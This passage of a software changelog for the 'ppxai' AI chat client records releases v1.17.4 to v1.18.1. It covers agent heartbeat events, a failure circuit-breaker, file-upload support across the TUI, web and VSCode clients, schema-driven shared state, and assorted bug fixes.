- **VSCode `chatPanel.ts` slimmed by 557 LoC** (243 added, 800 removed). The 35-case `handleSlashCommand` switch + ~12 bespoke handlers (`handleSpecCommand`, `handleShowCommand`, `handleEditCommand`, `handleCdCommand`, `handlePwdCommand`, `handleUsageCommand`, `renderCommandResult`, duplicate min-words validation in `handleAgentCommand`) deleted. Six chat-shaped commands (`/generate /explain /test /docs /debug /implement`) keep using `_backend.codingTask` via a `CHAT_SHAPED_TASKS` Map so the active editor's language + filename ride along.
- **Web `command-dispatcher.js` slimmed by 775 LoC**. The `STREAMING_COMMANDS` set keeps the chat-shaped commands streaming; everything else is `apiClient.executeCommand(name, args)` + envelope unwrap.
- **Engine `working_dir` mutation pipeline consolidated.** `_onWorkingDirChanged` is the single subscriber for `state.workingDir` changes — coordinates badge update, file-tree refresh, and SSE-piggyback drain. The four prior write paths (REST, /chat SSE, optimistic `/cd`, `/sessions/load`) write through `AppState`; the subscriber fires once.
- **`@query` fuzzy search** in `/show` emits `PROMPT_QUICK_PICK` on multiple matches instead of the prior "type the full path" text fallback. Cross-client UX: same picker shape on TUI/web/VSCode.
- **Test count: 2926 passing, 0 skipped** (was 2924 + 2 skipped at v1.18.0). The poppler-skipped PDF tests now run unconditionally after the pypdfium2 swap.

### Fixed

- **CI build jobs now install `--all-extras`** instead of `--extra build --extra server` (or `--tui`). Pre-existing bug surfaced during v1.18.1 release pre-flight: spec hiddenimports for `[data]` (pypdf, pypdfium2, openpyxl, python-pptx), `[gemini]` (google.genai), and `[search]` (ddgs) were silently dropped at PyInstaller time because the modules weren't in the build venv. Server binaries have shipped since v1.17.4 with broken PDF rasterization, since v1.16.0 with broken native Gemini, and similar silent gaps for web search. Runtime impact was graceful (users got "pdf2image is not installed" errors instead of crashes), so the bug went undetected for six releases. v1.18.1 is the first release where shipped binaries fulfil the published feature set.
- **`uv.lock` regenerated** after the pypdfium2 swap. The lock pinned `pdf2image 1.17.0`; CI's `uv sync --frozen` would have installed the stale package list and ignored the new `pypdfium2` entry in `pyproject.toml`.

### Deferred to v1.18.2

- **Agent loop unification across HTTP clients.** Validation unified in v1.18.1; loop body still runs client-side in VSCode and via the streaming `/chat` path on web because factory's `handle_agent` is TUI-shaped (`asyncio.run`, `console.print`). See [docs/archive/TODO-v1.18.2-agent-loop-unification.md](docs/archive/TODO-v1.18.2-agent-loop-unification.md).
- **`prompt_text` side-effect kind** for free-text follow-ups when `prompt_quick_pick`'s finite-choice shape doesn't fit. See [docs/archive/TODO-v1.18.2-prompt-text-kind.md](docs/archive/TODO-v1.18.2-prompt-text-kind.md).

### Docs

- New [docs/archive/release-notes/release-notes-v1.18.1.md](docs/archive/release-notes/release-notes-v1.18.1.md).
- New [docs/decisions/0001-keys-command-cross-client.md](docs/decisions/0001-keys-command-cross-client.md) (first ADR).
- [CLAUDE.md](CLAUDE.md) gains the §"Critical Architecture Pattern: Command Dispatch via Envelope (v1.18.1)" and §"Critical Architecture Pattern: State-Sync Determinism (v1.18.1)" sections (added during the work, not at release).

## [1.18.0] - 2026-04-25

### Added

- **P0 — Agent heartbeat primitives.** New observable primitive for the agent tool loop. `EventType.AGENT_BEAT` fires once per tool iteration with an `AgentBeatState.as_event_data()` payload (`{iteration, beat, tool, ok, failures, elapsed_s}`); `AGENT_RUN_START` / `AGENT_RUN_COMPLETE` / `AGENT_RUN_ERROR` bracket the run; `AGENT_ZOMBIE` fires when the circuit-breaker trips. `ppxai/engine/chat.py` emits these across all agent-mode paths, including both exit branches (completion and max-iterations) so observers see a clean lifecycle. `AgentBeatState` (`ppxai/engine/types.py`) is a dataclass with a JSON-serializable payload contract — tests pin the wire format.
- **P0 — `AppState.agent_beat` field.** Schema-driven (added to `app_state_schema.json`) and mirrored across Python / JS / TS — the engine writes the latest beat to AppState and clears it (empty dict) on run end, so every client sees the same canonical value. Included in `_SSE_SYNC_FIELDS` whitelist so the server pushes it automatically via `state_sync` events. No server code changes — the SSE generator is event-agnostic.
- **P0 — Zombie circuit-breaker.** New config key `tools.agent.zombie_threshold` (default 3; 0 disables) stops the tool loop after N consecutive failed iterations, emits `AGENT_ZOMBIE` + `AGENT_RUN_ERROR`, and returns cleanly instead of burning `max_iterations` on hallucinated retries. Reachable via `ppxai-config.json → tools.agent.zombie_threshold`.
- **P0 — Client renderers for `agent_beat`:**
  - **Rich TUI** — dim `⚙ iter N · tool · status · Xs` line after each tool group; red `⚠ Agent stopped — …` warning on zombie trip.
  - **Textual (ppxaide)** — persistent `⚙ iN · tool · Xs` status-bar badge with variant selection: `success` (ok), `error` (single fail), `warning` (2+ consecutive failures). Cleared when engine empties the field.
  - **Web** — header badge (`#agentBeatBadge`) between streaming-badge and usage-badge with matching `.warn` / `.error` CSS variants; auto-hide when idle.
  - **VSCode extension** — identical badge in the webview header; webview receives the payload over the existing `stateSync` channel.
- **P0 — Test coverage.** ~120 new tests across `test_agent_beat_primitives.py` (dataclass + EventType), `test_agent_beat_emission.py` (chat.py emission contract), `test_agent_beat_zombie.py` (circuit-breaker), `test_agent_beat_sse.py` (end-to-end through real EngineClient + server streaming), `test_agent_beat_textual_renderer.py` (ppxaide badge variant logic), plus additions to `test_common_event_handler.py` for the Rich TUI renderer. Stream-handler drift test (`test_stream_handler_dispatch.py`) and AppState sentinel tests (`test_app_state.py`) bumped accordingly. **Suite: 2458 passed, 0 regressions.**

### Changed

- **`tests/test_app_state.py` field-count sentinel** bumped from 18 → 19 to cover the new `agent_beat` field. Intentional friction per the "cross-client state through AppState" architecture pattern.
- **VSCode `AppState` TypeScript** — `SchemaField.type` widened to include `'object'` so the new `agentBeat` field validates cleanly against the schema at module init. `AgentBeatSnapshot` interface added alongside `ContextAttachment`.
- **`ppxai/tui/stream_handler.py` `NOOP_EVENTS` comment** updated to explain that ppxaide renders heartbeat through `AppState.agent_beat`, not the event bus — event-level silence here avoids double-rendering.

### Docs

- New [docs/archive/release-notes/release-notes-v1.18.0.md](docs/archive/release-notes/release-notes-v1.18.0.md).
- New §"Agent Heartbeat Primitives (v1.18.0)" in [docs/architecture.md](docs/architecture.md) documenting the emission contract, zombie-breaker semantics, and the AppState lifecycle.
- [ROADMAP.md](ROADMAP.md) v1.18.0 section split into "P0 heartbeat (landed)" and "AppState codegen + routing (planned)" blocks.

## [1.17.7] - 2026-04-19

### Fixed

- **`ppxai-desktop --version` reported a stale hardcoded version.** The desktop launcher had been misreporting its version at least since v1.17.4 — the frozen binary's `from ppxai.version import __version__` raised `ImportError` because `ppxai/__init__.py` transitively imports `pydantic`, `openai`, `rich`, `prompt_toolkit`, `fastapi`, and `uvicorn`, all of which are intentionally **excluded** from the desktop PyInstaller spec. The silent `except ImportError` fallback returned a hardcoded string that drifted on every release. `ppxai-desktop.py` now loads `ppxai/version.py` directly by file path via `importlib.util.spec_from_file_location`, bypassing the package `__init__` entirely. The spec ships `ppxai/version.py` as a data file so `sys._MEIPASS` resolves correctly in the frozen binary. No more hardcoded version string anywhere in the desktop launcher; the binary always matches the source of truth. Discovered during the post-v1.17.6 install-on-dev-machine rebuild when the fresh desktop binary was still reporting 1.17.4.

## [1.17.6] - 2026-04-19

### Fixed

- **R19 — MessageBox rendering gap for `uploaded_file` blocks.** The ppxaide Textual widget's `_normalize_content_to_text` was missing the R5 Stage 6 branch; assistant messages with PDF/Office attachments rendered as `[uploaded_file]` instead of `[File: name (media_type)]` — inconsistent with Rich TUI, web, and VSCode clients. Now uniform across all four clients.
- **R19 — `AppState` listener dispatch wasn't isolated.** One listener raising during `set()` / `update()` silently broke the chain for every subsequent listener on the same field. Now wraps each callback in a try/except with a warning log — matches the `SessionManager.on_messages_changed` policy that already existed for session mutations. Prevents a buggy widget listener from wedging other observers mid-stream.

### Changed

- **R5 — promoted uploaded-file attachments to a first-class content type** (`{"type": "uploaded_file", "name", "media_type", "file_id", "summary", "extra"}`). PDFs, Office documents, and large CSVs previously lived as `<uploaded_file>` XML markers embedded inside `{"type": "text"}` content blocks; every consumer had to regex-parse text to find attachments, and clients rendered the raw XML. The new block type eliminates the string parsing — `refresh_context_attachments`, `remove_context_attachment`, and the R10 multimodal-cache predicate now dispatch on `block["type"]`; web and VSCode clients render a compact `[Attached: name (media_type)]` badge.
  - **Byte-identical LLM-facing strings.** Provider adapters (OpenAI, OpenAI-compat, OpenAI-native chat + Responses, Gemini, Perplexity) flatten every `uploaded_file` block back to the legacy `<uploaded_file>...</uploaded_file>` text marker via `flatten_uploaded_file_blocks()` before the API call. The flatten uses the same `format_uploaded_file_reference()` helper the producers used pre-R5, so model behavior and token counts don't drift. An explicit test asserts this equality.
  - **Backward compatible.** Sessions saved by v1.17.5 and earlier continue to load correctly — consumers recognize both the structured block and the legacy text marker, so a mid-rollout session with both shapes interleaved works too. Session round-trip preserves every field.
  - **Staged rollout.** Six commits on `bugfix/v1.17.6`: schema helpers, provider flatten, dual-read consumers, producer flip, R10 cache predicate + session round-trip, client renderers. Each stage independently reversible.
  - Producers flipped: `_preprocess_csv` (large-CSV lazy-load path), `_preprocess_pdf`, `_preprocess_office` (Excel/PPTX/DOCX) in `ppxai/engine/file_preprocessing.py`.
  - 37 new tests across `tests/test_uploaded_file_block.py`, `tests/test_r5_provider_flatten.py`, `tests/test_r5_dual_read.py`, `tests/test_r5_end_to_end.py`, `tests/test_r5_session_round_trip.py`.

### Added

- **R19 — targeted regression coverage for ppxaide multimodal flow.** 21 tests in `tests/test_r19_ppxaide_multimodal.py` covering the four failure modes the original R19 report flagged: mixed text+image+uploaded_file rendering, full multimodal agent-turn event ordering (STREAM_START → AGENT_INTERMEDIATE_PROSE → TOOL_GROUP_* → STREAM_END all routed via the blinker bus), `pending_files` lifecycle (clear on success, no cross-send contamination, clear even when engine raises), and `context_attachments` mid-stream listener resilience. The act of writing the tests surfaced the two bugs fixed above.

## [1.17.5] - 2026-04-19

### Fixed

- **R9 — `validate_and_fix_alternation` silently dropped `tool_calls`.** When collapsing two consecutive assistant messages, the "longer text wins" heuristic would discard a message carrying native `tool_calls[]` (which typically has empty `content`) in favour of a shorter plain-text sibling. `ppxai/engine/session.py` now prefers messages with non-empty `tool_calls` regardless of text length; when both or neither carry tool_calls, the longer message still wins. Also upgrades the trailing-user-drop log line to `DROPPED UNSENT USER PROMPT` with a 120-char preview so `/save` immediately after pressing Enter is diagnosable instead of silent. 3 new tests in `tests/test_tool_messages.py::TestAlternationValidationWithToolMessages`.
- **R15 — VSCode context-only chat requests returned 400 from Perplexity.** When the VSCode webview sent a chat with empty user content, `chatPanel.ts` still prepended the workspace `[Context: ...]` block and dispatched it; Perplexity's strict alternation check then rejected the resulting request. Two-layer fix: (1) `chatPanel.ts::handleChat` now rejects empty user content with an inline error bubble before any context injection; (2) server-side `POST /chat` detects empty-or-context-only bodies via `_is_empty_or_context_only()` and returns an SSE error event without acquiring the chat lock or reaching the provider. 13 new tests in `tests/test_chat_route_r15.py`.
- **R16 — ppxaide silently dropped engine events.** The Textual TUI's stream-event dispatcher only covered 15 of 21 `EventType` members; the remaining six (including `CONTEXT_INJECTED`) fell through to a debug-level no-op. Refactored `ppxai/tui/stream_handler.py` into two explicit sets — `EVENT_MAP` for events routed to UI bus signals, `NOOP_EVENTS` for events ppxaide intentionally ignores (`STATE_SYNC`, agent loop events, `STATUS`). Unknown types now log an actionable WARNING that names the file to edit. Added drift test `tests/test_stream_handler_dispatch.py` that fails if a new `EventType` is added without updating either set.
- **R17 — Gemini `'NoneType' object is not iterable` regression guard.** Audit of `ppxai/engine/providers/gemini.py` confirmed all `.candidates` / `.content.parts` access sites are properly guarded (original fix commit `6feb406b` is in the v1.17.4 tag; the reported log came from a pre-tag binary). Added 4 regression tests in `tests/test_gemini_null_parts.py` covering null `parts`, empty `candidates`, null `content`, and the `chat_sync_simple` helper so the triple guard can't silently regress.
- **R18 — `/attach <path>` error UX now surfaces close matches.** When a user typed the wrong directory (e.g. `/attach resources/foo.png` when the file lives in `docs/`), the bare "no such file" message forced blind retries. `_not_found_error()` in `ppxai/commands/attach.py` now enumerates the parent directory and lists the 5 closest file names via `difflib.get_close_matches`. If the parent doesn't exist, it walks up to the first existing ancestor and suggests similarly-named sibling directories.
- **R10 — `_has_multimodal_attachments()` cached to fix per-save O(N) scan.** Long tool-heavy conversations were walking every message on every auto-save to decide flat vs. directory session format. Result is now cached on `SessionManager._multimodal_cache` — `add_message` eagerly flips it to `True` when a multimodal part arrives; mutation sites that could remove multimodal content (`remove_last_message`, `clear`, `load`, `reset_for_model_switch`, `validate_and_fix_alternation`) invalidate appropriately. 500-msg session × 20 saves: 0 rescans after warm-up.
- **R8 — `_count_csv_rows_cols()` no longer materializes the full file.** R3 made the row-count streaming (O(1) rows) but left `_decode_text(data)` in place, producing a multi-MB Python string for a 10 MB CSV just to sniff the delimiter. Now decodes only the first 8 KB head for the sniff, then streams the raw bytes through `TextIOWrapper(BytesIO(data))` so `csv.reader` pulls one row at a time. 10 MB CSV: tracemalloc peak drops from ~20 MB to under 2 MB. 9 tests in `tests/test_count_csv_streaming.py` with an explicit memory-bound regression guard.

### Added

- **R12 Option 1 — `EventType.AGENT_INTERMEDIATE_PROSE` surfaces model narrative between tool iterations.** During multi-step tool-calling loops the engine was stripping tool-call JSON out of each iteration's response and discarding the rest, leaving the UI silent for 5–15 seconds between tool bubbles even when the model was narrating ("I'll check the config next…"). `chat_with_tools` now emits `AGENT_INTERMEDIATE_PROSE` with the stripped prose right before `TOOL_GROUP_START` for every iteration that produced narrative (empty responses skip the event so tool-only models don't trigger empty bubbles). Rich TUI renders as a `[dim italic]` preamble; ppxaide routes through a new `Events.ENGINE_AGENT_INTERMEDIATE_PROSE` bus signal to `add_system_message` in the chat view. Web/VSCode inherit automatically via SSE pass-through — they'll render as text until per-client styling ships. Full streaming tool loop (Option 3) remains deferred to v1.18.x as a provider-adapter sweep. 2 new tests in `tests/test_tool_messages.py::TestMultiToolExecution`.

## [1.17.4] - 2026-04-12

### Added

- **File Upload Phase 2 — Engine Foundation**
  - **SessionFileStore** (`ppxai/engine/session_store.py`) — content-addressed file IDs, staging-to-session directory lifecycle, save/get/cleanup/move_to_session/restore_from_session
  - **Engine wiring** — EngineClient owns SessionFileStore; session serialize/deserialize rewrites inline base64 to/from file_id references; dual-format sessions (flat .json for text-only, directory with uploads/ for multimodal); `context_attachments` schema extended with `file_id` field
  - **`/attach remove`** — `/attach remove <name>` and `/attach remove all` evict committed attachments from session history; `EngineClient.remove_context_attachment()` method
  - **File preprocessing** (`ppxai/engine/file_preprocessing.py`) — central dispatcher `preprocess_file()`, routes images/text/PDF/Office per model vision capability
  - **Image validation** (`ppxai/engine/image_validation.py`) — magic-byte sniffing (PNG/JPEG/WEBP/GIF), provider-aware size limits, dimension extraction from headers, token cost estimation
  - **`supports_vision`** flag on `ModelProfile` — set for GPT-5.x, GPT-4.x, Gemini 2.5/3/3.1, Gemma 4, Sonar/Sonar Pro, local VL models; convenience function `supports_vision(model_id)`
  - **VL sidecar config** — `tools.vision_model` section in config (endpoint, model, auto_caption, prompt); `EngineClient.has_vision_model()` + `caption_image()` methods
  - **PDF tools** (`ppxai/engine/tools/builtin/pdf_tools.py`) — `ReadPdfTool` (text extraction by pages) and `GetPdfPageImageTool` (rasterization to PNG data URI); guarded by pypdf import
  - **`[data]` deps** extended with `pypdf>=4.0` and `pdf2image>=1.17`
- **`/doctor` command** (`ppxai/commands/doctor.py`) — read-only config advisor with deprecation table (`ppxai/engine/model_deprecations.py`); scans user config, reports dead/deprecated/new/recommended models
- **Gemini 3.1 Flash Lite** + **Gemma 4 family** (31B, 26B MoE, E4B, E2B) added to ppxai-config.example.json and model_profiles.py
- **Gemini deprecation flags** — 2.0/2.5 models flagged with shutdown dates; `gemini-3-pro-preview` removed (shut down March 2026)
- **File Upload Phase 3 — Server API**
  - `ChatRequest.files[]` Pydantic model (`FileAttachment`) in `ppxai/server/models.py`
  - Chat route preprocessing integration — `preprocess_file()` per attachment in `ppxai/server/routes/chat.py`
  - `context_attachments` added to `state_sync` SSE whitelist for cross-client push
  - `POST /complete` server endpoint (`ppxai/server/routes/completion.py`) for cross-client autocomplete
  - `GET /files/serve/{file_id}` endpoint for raw binary serving of session files
  - `GET /files/preview/{file_id}?slide=N` endpoint for PPTX slide rendering via LibreOffice headless
- **File Upload Phase 4 — Excel + PPTX Tools**
  - `ReadExcelSheetTool`, `ListExcelSheetsTool`, `ListExcelChartsTool`, `RenderExcelChartTool` in `ppxai/engine/tools/builtin/excel_tools.py`
  - `ListPptxSlidesTool`, `ReadPptxSlideTextTool`, `RenderPptxSlideTool`, `SummarizePptxVisualTool` in `ppxai/engine/tools/builtin/pptx_tools.py`
  - **`summarize_pptx_visual`** — renders all slides via LibreOffice headless, captions each via VL sidecar (Qwen3-VL-8B), returns visual descriptions in a single tool call (replaces N×`read_pptx_slide_text` iterations)
  - **`ReadDocxTool`** (`read_docx`) in `ppxai/engine/tools/builtin/docx_tools.py` — extracts text from .docx via stdlib zipfile + xml.etree (no python-docx dependency)
  - **`ReadCsvTool`** (`read_csv`) + **`ListCsvColumnsTool`** (`list_csv_columns`) in `ppxai/engine/tools/builtin/csv_tools.py` — lazy-loading for large CSVs (>50KB) stored in SessionFileStore; row ranges, column filtering, markdown/CSV output
  - **CSV preprocessing threshold** — CSVs >50KB stored with `<uploaded_file>` reference instead of inlining; model uses tools on demand
  - **Type-specific tool hints** — `<uploaded_file>` references now suggest the correct tool per file type (read_docx for Word, list_excel_sheets for Excel, summarize_pptx_visual for PPTX)
- **File Upload Phase 5 — Web Client UI**
  - Paperclip attach button + hidden file input in `ppxai/web/index.html`
  - Drag-drop zone on input container + body-level drop handler
  - Attachment badge strip with image thumbnails below input
  - Inline clickable thumbnails in user message bubbles — images open split panel lightbox, PDFs open split panel embed, other files show text preview
  - `pendingFiles[]` staging array, cleared on send; `stream-handler.js` accepts `files` parameter
  - **SheetJS** (`xlsx.full.min.js`) for client-side Excel preview with `DataTableViewer` (sort, filter, pagination, sheet tabs)
  - **PPTX slide viewer** — prev/next navigation with LibreOffice-rendered slide images via `/files/preview` endpoint
  - **PDF preview** — Blob URL + `<iframe>` (replaces `data:` URI `<embed>` which fails for large PDFs)
  - **Resizable split panel** — drag handle between chat and preview, sets `flex-basis`
  - **Attachment badge** — clickable context indicator at status strip, fetches file via `file_id` for preview
- **File Upload Phase 6 — VSCode Client**
  - Webview file picker (`attachBtn` + `fileInput` + drag-drop with overlay)
  - `pendingFiles` staging with image thumbnail previews, `renderPendingBadges()`, `removePendingFile()`
  - `sendMessage` includes `files` in `postMessage` to extension host
  - `chatPanel.ts` handles `files` field, forwards to `httpClient.ts` `chat()` method
  - Inline attachment thumbnails in user message bubbles (images render, files show badge)
  - Context attachments badge from SSE `state_sync` — shows file count in status area
  - Dynamic autocomplete via `POST /complete` — replaces hardcoded 27-entry command list with live CommandFactory (56+ entries), path arguments, @file refs
  - `httpClient.complete()` method for server-side completion
- **File Upload Phase 7 — Textual TUI**
  - FileTree `a` key binding emits `FileAttach` message, handled by `on_file_tree_file_attach`
  - `Ctrl+U` shortcut (`action_attach_shortcut`) toggles file tree for attach
  - Send integration: `pending_files` consumed via `build_multimodal_content()` before `engine.chat()`
  - Public `pending_files` attribute on `PPXAIDEApp` for `CommandContext` proxy
- **CompletionProvider** (`ppxai/engine/completion.py`) — engine-layer `complete()` function is the **single source of truth** for autocomplete across all 4 clients. Rich + Textual call in-process; Web + VSCode call via `POST /complete`. Three-phase delivery:
  - **Task #11 (initial):** extracted `complete()` from Rich TUI, added `POST /complete` route, refactored Rich `PPXAICompleter` to delegate
  - **Cross-client unification:** extended `complete()` to own **all** completion sources: slash commands + aliases + `/quit`/`/exit` builtins, path args, @file refs, `@git`/`@tree`/`@clipboard`/`@url` context providers, `/tools`/`/usage`/`/checkpoint`/`/status`/`/theme` subcommands (both first- and second-level args like `/usage show <mode>`, `/theme emoji on/off`, `/checkpoint backend <backend>`, `/tools help <tool>`), dynamic `/model <name>` (pulled from active provider config), dynamic `/provider <name>` (pulled from `PROVIDERS`)
  - **Parity rollout:** Web + VSCode now receive subcommand, model, provider, tool-help, and context-provider suggestions that previously only existed in Rich and Textual. Server route passes `current_provider` and live `tool_names` from `s.engine.tool_manager.list_tools()`
  - **Client simplification:** Rich `PPXAICompleter` reduced from ~594 lines to ~85 (pure glue). Textual `TextualCompleter` reduced from ~238 lines to ~100. VSCode webview `@` flow unified with `/` flow — both trigger `POST /complete` through one code path. Legacy `handleSearchFilesForAutocomplete` + `fileSuggestions` message type retired in VSCode extension. All client-side subcommand tables (`TOOLS_SUBCOMMANDS`, `THEME_NAMES`, `USAGE_SUBCOMMANDS`, `CHECKPOINT_SUBCOMMANDS`, `STATUS_SUBCOMMANDS`, etc.) deleted — the engine owns them
  - **Stable schema:** every completion item carries `{text, display, description, kind, replace_start}`. New `kind` values: `subcommand`, `tool`, `model`, `provider`, `theme`, `context_ref`
  - **Tests:** `tests/test_completion_provider.py` grew from 21 to 39 tests (new classes `TestContextProviderCompletion`, `TestSubcommandCompletion`, `TestDynamicCompletion`). Deleted stale `TestDynamicCommandList`/`TestCacheInvalidation` in `test_completer_dynamic.py` that pinned the old Rich-internal cache. Suite: 2262 passing, zero regressions
- **Schema-driven cross-language AppState** — golden source of truth for Python/Web/VSCode state field definitions
  - **`ppxai/engine/app_state_schema.json`** — single canonical JSON file declaring all 18 AppState fields (Python snake_case name, JS/TS camelCase name, type, default value, group, doc). Every client derives its field map from this file at startup
  - **Python** (`ppxai/engine/app_state.py`) loads via `importlib.resources.files("ppxai.engine") / "app_state_schema.json"`. `AppState.FIELDS` is now derived from `AppState.SCHEMA`; mutable defaults are cloned per instance to prevent inter-instance leakage
  - **Web** (`ppxai/web/shared/app-state.js`) reads from `window.APP_STATE_SCHEMA`, injected into `index.html` by `ppxai/server/routes/static.py::serve_index` before the `shared/app-state.js` tag. Synchronous at module load, no fetch round-trip, no async bootstrap. `AppState` derives `_pythonToJs` and defaults dynamically from the injected schema
  - **VSCode** (`vscode-extension/src/appState.ts`) loads the bundled schema via `fs.readFileSync()` from `vscode-extension/resources/app-state-schema.json`. The bundled copy is kept in sync with the Python source by `vscode-extension/scripts/sync-schema.js`, wired into `package.json` as a `precompile`/`prewatch` hook so every `npm run compile` validates and refreshes the copy. `AppState.SCHEMA`, `PYTHON_TO_TS`, and defaults are all derived from the loaded JSON
  - **`GET /schema/app-state`** server endpoint (`ppxai/server/routes/schema.py`) relays `ppxai.engine.app_state.SCHEMA` verbatim as JSON — used for HTML injection and available for any future diagnostic tooling that needs to know "what fields does AppState declare?"
  - **Drift detection is architectural, not runtime**: `TestSchemaDTO::test_vscode_bundled_copy_matches_canonical` does byte-for-byte equality between `ppxai/engine/app_state_schema.json` and `vscode-extension/resources/app-state-schema.json`; CI fails if someone edits one without running `npm run sync-schema`. `updateFromPython()` on both clients also logs a runtime drift warning if the server pushes an unknown field, covering the server-and-client-on-different-versions case
  - **`updateFromPython(payload)`** method on both Web and VSCode `AppState` classes is the single cross-language boundary. Callers hand in snake_case Python payloads and get back a mapped camelCase object. `handleStateSync` in `app.js` and the `state:sync` handler in `chatPanel.ts` both shrink to one translation call plus side-effect dispatch
  - **Tests:** added `TestSchemaDTO` class (11 tests) pinning schema format, byte-equality of the bundled VSCode copy, field name case conventions, type/default matching, and a TUI source-scan test that catches Rich/Textual drift from the schema; added `tests/test_schema_endpoint.py` (10 tests) covering the `GET /schema/app-state` endpoint and the HTML injection pipeline; added `TestAppStateFieldCoverage::test_mutable_defaults_not_shared_between_instances` to pin the per-instance default cloning. Suite: 2288 passing, zero regressions
  - **Adding a new AppState field** is now a one-line edit to `app_state_schema.json` + a sentinel-count bump in the Python test + (until v1.18.x codegen lands) adding the field to the hand-maintained `AppStateFields` TypeScript interface. Everything else propagates automatically: Python FIELDS, server endpoint, HTML injection, web AppState, VSCode bundled copy via precompile hook, and the drift tests all pick up the change without further edits
  - **Rule fix:** hoisted the two lazy imports (`CommandFactory`, `engine_complete`) in `ppxai/rich/main.py` — no more `TYPE_CHECKING`-style dodges, all imports at module top per the project's DAG rule
- **EngineClient second decomposition pass** — `ppxai/engine/client.py` shrunk from 1396 → **977 lines** (−419) to undo the growth that accumulated during v1.17.4 Phase 2-7 file upload work
  - **`ppxai/engine/multimodal_ops.py`** (new, 415 lines) — owns `_refresh_context_attachments`, `get_context_attachments`, `remove_context_attachment`, `has_vision_model`, `caption_image`. All multimodal context-tracking + VL sidecar logic in one focused module.
  - **`ppxai/engine/provider_ops.py`** (new, 274 lines) — owns `set_provider`, `list_providers`, `get_current_provider`, `set_model`, `list_models`, `get_current_model`, plus the module-private helpers `_apply_model_switch` and `_log_model_hints_transition`. All provider/model switching logic in one place.
  - **`ppxai/engine/client.py`** — now a thin facade: every extracted method became a one-line delegation to the corresponding ops module. Public API unchanged; all 2288 tests still pass. The original v1.17.1 target was 955 lines after the first decomposition (checkpoint_ops + consent_ops + bootstrap_ops); this pass adds session_ops + multimodal_ops + provider_ops and lands at 977 — within 22 lines of the target, and well below the pre-v1.17.4 baseline of 1588.
  - **Engine layer totals:** client.py (977) + 6 ops modules (1408) = 2385 lines, vs. pre-v1.17.1 1588-line monolith. The total code is larger because the ops modules have focused docstrings and clear separation, but each file is now small enough to audit independently.
- **Textual TUI Ctrl+U fix** — `action_attach_shortcut` used to just call `action_toggle_file_tree()`, which meant pressing Ctrl+U twice closed the tree instead of focusing it. Now: if the tree is hidden, show it; then focus the tree widget regardless, so the user can immediately press `a` to attach. Ctrl+B remains the show/hide toggle. ([ppxai/tui/app.py:1799-1820](ppxai/tui/app.py#L1799-L1820))
- **CLAUDE.md route module count** — updated from "13 route modules" to "17 route modules" reflecting v1.17.4 additions (`completion.py`, `file_serve.py`, `preview.py`, `schema.py`)

### Fixed

- **`/save <name>`** now honors the name argument (was silently ignored)
- **`/ls <file>`** shows single-file entry (shell ls semantics, was error before)
- **`/save` warning** when pending attachments haven't been sent yet
- **Session autorestore** for directory-format sessions (line 130 check in `sessions.py`)
- **Context attachment badge visibility** — `classList` toggle instead of inline style
- **Inline attachment thumbnails** — clickable via global data map + `onclick`; `_openImagePreview` lightbox uses Blob URL instead of blocked `data:` URI navigation
- **Split panel preview** for images (zoom toggle) and PDFs (iframe embed)
- **Terminal PTY on Windows** — guarded Unix-only imports (`fcntl`, `pty`, `termios`) so server starts on Windows; WebSocket returns clear error instead of crash
- **ppxai-desktop version** — added `ppxai.version` hidden import to PyInstaller spec; updated fallback version

### Fixed (late-breaking, 2026-04-12 release day)

Landed after the initial v1.17.4 changelog draft during live release
testing. Pre-merge review by gpt-5.4 and gemini-3-flash surfaced
seven issues (R1–R7); R11 and R13 were discovered during testing;
supporting infrastructure fixes (event bus, session state, debug-log
persistence, disk-scan fallback) all landed this day.

- **R1 — `/attach remove` PDF/Office parity.** The remover only
  handled structured `image_url`/`input_file`/`file` blocks; PDFs
  and Office docs surface as `<uploaded_file>` markers inside text
  blocks and silently slipped through. Remover now walks text
  blocks too, stripping matching markers while preserving
  surrounding user text. ([ppxai/engine/multimodal_ops.py](ppxai/engine/multimodal_ops.py))
- **R2 — `ChatRequest.files` mutable default** → `Field(default_factory=list)`
  in `ppxai/server/models.py`.
- **R3 — `_count_csv_rows_cols` streaming.** Stream-count rows via
  `sum(1 for _ in reader)` instead of `list(reader)`; O(1) memory
  for the count step. (R8 for the full streaming decode lives in
  v1.17.5 TODO.)
- **R4 — `has_vision_model` → `has_vision_sidecar` rename.** The
  name was ambiguous (sidecar config vs. active-model capability).
  Renamed with a back-compat alias on `EngineClient`.
- **R6 — shared `<uploaded_file>` marker helpers** in
  `ppxai/engine/uploaded_file.py`. Single source of truth for
  format + parse + targeted strip; replaces inline regex and
  inline f-strings at 4 sites.
- **R7 — file_id-aware `/attach remove` + ambiguity detection.**
  Accepts name, file_id, short_id (8+ char suffix), or "all".
  Same-name collisions return an AMBIGUOUS warning listing each
  match's short_id instead of silently wiping all matches.
  `refresh_context_attachments` dedup no longer falls back to name
  when `file_id` is empty — two legacy same-name blocks now
  surface as two badges, not silently collapsed into one.
- **R11 — atomic flat↔directory session transition.** Two-layer
  fix: (1) duplicate-format detector in `_resolve_session_load_path`
  logs a WARNING and picks the newer format by mtime when both
  coexist, (2) atomic rename in `_write_session_json` stages the
  directory as `<name>.tmp/` and `os.rename`s into place before
  unlinking the old flat file. A crash between steps is recoverable
  without producing duplicate sessions.
- **R13 — post-write syntax validation to block silent file
  corruption.** All four file-editing tools (`apply_patch`,
  `replace_block`, `insert_text`, `delete_lines`) now run a cheap
  language-specific parser on the candidate content BEFORE
  committing the write. On parse failure the file is left untouched
  and the tool returns a clear error telling the model to re-read
  with more context and retry. Supported: `.py` (`ast.parse`),
  `.json` (`json.loads`), `.yaml`/`.yml` (`yaml.safe_load`),
  `.toml` (`tomllib.loads`), `.js`/`.mjs`/`.cjs` (`node --check`
  best-effort). Others pass-through. Discovered live on 2026-04-12
  with gemini-3.1-pro-preview: `apply_patch` corrupted two files
  and reported "✓ Successfully applied patch" anyway. R14 follow-up
  (Go, Zig, Terraform, TS/Ruby/Shell) tracked for v1.18.x.
- **Textual TUI event bus — coroutine-drop fix.** Handlers registered
  as `lambda s, **kw: _sh.on_stream_end(self, s, **kw)` were sync
  lambdas that forwarded to async functions. The event bus took
  the sync path, the lambda returned a coroutine, Python discarded
  it. `on_stream_end` body never ran → STREAM_END fired but the
  chat view never received `add_assistant_message()`. Symptom: "I
  see status change to Ready but no response text appeared."
  Event bus now detects returned coroutines via
  `asyncio.iscoroutine()` and schedules them with
  `asyncio.create_task`. Regression test pins the exact lambda
  wiring. ([ppxai/tui/event_bus.py](ppxai/tui/event_bus.py))
- **Textual TUI event bus — kwarg mismatch.** Separate pre-existing
